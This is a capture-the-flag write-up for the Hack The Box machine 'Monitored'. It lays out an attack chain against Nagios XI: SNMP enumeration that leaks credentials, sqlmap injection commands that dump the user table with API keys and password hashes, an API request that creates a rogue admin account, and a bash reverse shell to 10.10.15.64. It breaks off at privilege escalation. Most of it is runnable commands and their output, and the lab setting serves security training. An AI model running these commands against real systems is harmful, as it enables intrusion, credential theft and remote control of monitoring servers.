---
name: Monitored
difficulty: Medium
os: Linux
thumbnail: https://labs.hackthebox.com/storage/avatars/d4988810825d26acb2e84ca0ac9feaf4.png
active: false
---

# SNMAP Walk

`snmpbulkwalk -v 2c -c public monitored.htb 1 > snmpwalk.out`

Output:

```
iso.3.6.1.2.1.25.4.2.1.5.800 = STRING: "-q --background=/var/run/shellinaboxd.pid -c /var/lib/shellinabox -p 7878 -u shellinabox -g shellinabox --user-css Black on Whit"
iso.3.6.1.2.1.25.4.2.1.5.806 = STRING: "-q --background=/var/run/shellinaboxd.pid -c /var/lib/shellinabox -p 7878 -u shellinabox -g shellinabox --user-css Black on
iso.3.6.1.2.1.25.4.2.1.5.1455 = STRING: "-u svc /bin/bash -c /opt/scripts/check_host.sh svc XjH7VCehowpR1xZB"
iso.3.6.1.2.1.25.4.2.1.5.1456 = STRING: "-c /opt/scripts/check_host.sh svc XjH7VCehowpR1xZB"
```

user: `svc`
pass: `XjH7VCehowpR1xZB`

# Enumerate /nagiosxi

`gobuster dir -u https://nagios.monitored.htb/nagiosxi/ -w /usr/share/seclists/Discovery/Web-Content/big.txt -k  -t 4 --delay 1s -o gobuster.out`

We find /nagiosxi/api, ran a fuzz on it.
`wfuzz -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --hc 404 https://nagios.monitored.htb/nagiosxi/api/FUZZ`

It finds /v1, so we'll fuzz that instead.
`wfuzz -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --hc 404 https://nagios.monitored.htb/nagiosxi/api/v1/FUZZ`

It's full of thousands of endpoints, going to look at the api docs.

First search shows how tokens are utilized:
`https://www.nagios.org/ncpa/help/2.0/api.html`

Couldn't find much about authentication, but I did find this forum post:
`https://support.nagios.com/forum/viewtopic.php?t=58783`

Someone responds with a curl command used to authenticate, entering the `svc` creds, we get an api token.
`curl -XPOST -k -L 'https://nagios.monitored.htb/nagiosxi/api/v1/authenticate?pretty=1' -d 'username=svc&password=XjH7VCehowpR1xZB&valid_min=5'`

Going back I went to the login site and I added `?token=...` as a query and we're in the panel now.

API key for svc user found under profile: `2huuT2u2QIPqFuJHnkPEEuibGJaJIcHCFDpDb29qSFVlbdO4HJkjfg2VpDNE3PEK`

# Using sqlmap

To start I ran sqlmap to find what available databases there were:
`sqlmap -u "https://nagios.monitored.htb/nagiosxi/admin/banner_message-ajaxhelper.php" --data="id=3&action=acknowledge_banner_message" --cookie "nagiosxi=busp3tpjtbvc4tngeg8or3sg2t" --dbs`

```
available databases [2]:
[*] information_schema
[*] nagiosxi
```

Now we'll target nagiosxi and dump the tables:
`sqlmap -u "https://nagios.monitored.htb/nagiosxi/admin/banner_message-ajaxhelper.php" --data="id=3&action=acknowledge_banner_message" --cookie "nagiosxi=busp3tpjtbvc4tngeg8or3sg2t" -D nagiosxi --tables`

```
Database: nagiosxi
[22 tables]
+-----------------------------+
| xi_auditlog                 |
| xi_auth_tokens              |
| xi_banner_messages          |
| xi_cmp_ccm_backups          |
| xi_cmp_favorites            |
| xi_cmp_nagiosbpi_backups    |
| xi_cmp_scheduledreports_log |
| xi_cmp_trapdata             |
| xi_cmp_trapdata_log         |
| xi_commands                 |
| xi_deploy_agents            |
| xi_deploy_jobs              |
| xi_eventqueue               |
| xi_events                   |
| xi_link_users_messages      |
| xi_meta                     |
| xi_mibs                     |
| xi_options                  |
| xi_sessions                 |
| xi_sysstat                  |
| xi_usermeta                 |
| xi_users                    |
+-----------------------------+
```

Now we'll dump xi_users:
`sqlmap -u "https://nagios.monitored.htb/nagiosxi/admin/banner_message-ajaxhelper.php" --data="id=3&action=acknowledge_banner_message" --cookie "nagiosxi=busp3tpjtbvc4tngeg8or3sg2t" -D nagiosxi -T xi_users --dump`

```
+---------+---------------------+----------------------+------------------------------------------------------------------+---------+--------------------------------------------------------------+-------------+------------+------------+-------------+-------------+--------------+--------------+------------------------------------------------------------------+----------------+----------------+----------------------+
| user_id | email               | name                 | api_key                                                          | enabled | password                                                     | username    | created_by | last_login | api_enabled | last_edited | created_time | last_attempt | backend_ticket                                                   | last_edited_by | login_attempts | last_password_change |
+---------+---------------------+----------------------+------------------------------------------------------------------+---------+--------------------------------------------------------------+-------------+------------+------------+-------------+-------------+--------------+--------------+------------------------------------------------------------------+----------------+----------------+----------------------+
| 1       | admin@monitored.htb | Nagios Administrator | IudGPHd9pEKiee9MkJ7ggPD89q3YndctnPeRQOmS2PQ7QIrbJEomFVG6Eut9CHLL | 1       | $2a$10$825c1eec29c150b118fe7unSfxq80cf7tHwC0J0BG2qZiNzWRUx2C | nagiosadmin | 0          | 1701931372 | 1           | 1701427555  | 0            | 0            | IoAaeXNLvtDkH5PaGqV2XZ3vMZJLMDR0                                 | 5              | 0              | 1701427555           |
| 2       | svc@monitored.htb   | svc                  | 2huuT2u2QIPqFuJHnkPEEuibGJaJIcHCFDpDb29qSFVlbdO4HJkjfg2VpDNE3PEK | 0       | $2a$10$12edac88347093fcfd392Oun0w66aoRVCrKMPBydaUfgsgAOUHSbK | svc         | 1          | 1699724476 | 1           | 1699728200  | 1699634403   | 1712219423   | 6oWBPbarHY4vejimmu3K8tpZBNrdHpDgdUEs5P2PFZYpXSuIdrRMYgk66A0cjNjq | 1              | 4              | 1699697433           |
+---------+---------------------+----------------------+------------------------------------------------------------------+---------+--------------------------------------------------------------+-------------+------------+------------+-------------+-------------+--------------+--------------+------------------------------------------------------------------+----------------+----------------+----------------------+
```

Out of this we find a hash and an API key for admin@monitored.htb:
PASSWORD: `$2a$10$825c1eec29c150b118fe7unSfxq80cf7tHwC0J0BG2qZiNzWRUx2C`
API Key: `IudGPHd9pEKiee9MkJ7ggPD89q3YndctnPebJEomFVG6Eut9CHLL`

The hash isn't crackable.

# Exploiting Admin API

To look at the api docs I downloaded the 5.11.0 release from their site and looked through it:
https://assets.nagios.com/downloads/nagiosxi/versions.php

Here we find the file /nagiosxi/basedir/html/api/includes/utils-system.inc.php
On line 112 we find the endpoint `user` which calls the function `api_system_add_user($args)`. In this function it details the args needed to create an account.
`curl -XPOST "https://nagios.monitored.htb/nagiosxi/api/v1/system/user?apikey=IudGPHd9pEKiee9MkJ7ggPD89q3YndctnPeRQOmS2PQ7QIrbJEomFVG6Eut9CHLL&pretty=1" -d 'username=cinder&email=cinder%40yo.com&name=Cinder&password=12345678&auth_level=admin' --insecure`

# Admin Panel

If we navigate to`Configure > Core Config Manager > Commands` we can add a command and get a shell:
`bash -c 'bash -i -p >& /dev/tcp/10.10.15.64/8181 0>&1'`

If we navigate to`Configure > Core Config Manager > Services` we can then run the command we created.

# Priveledge Escalation

After running linpeas we find out that we can run
